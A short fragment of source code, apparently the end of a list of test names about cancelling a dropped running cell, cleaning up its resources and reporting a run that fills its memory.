            "dropping_a_running_cell_cancels_it_and_cleans_its_resources",
            "a_run_that_fills_its_memory_is_told_as_that",
        ],
    )
}
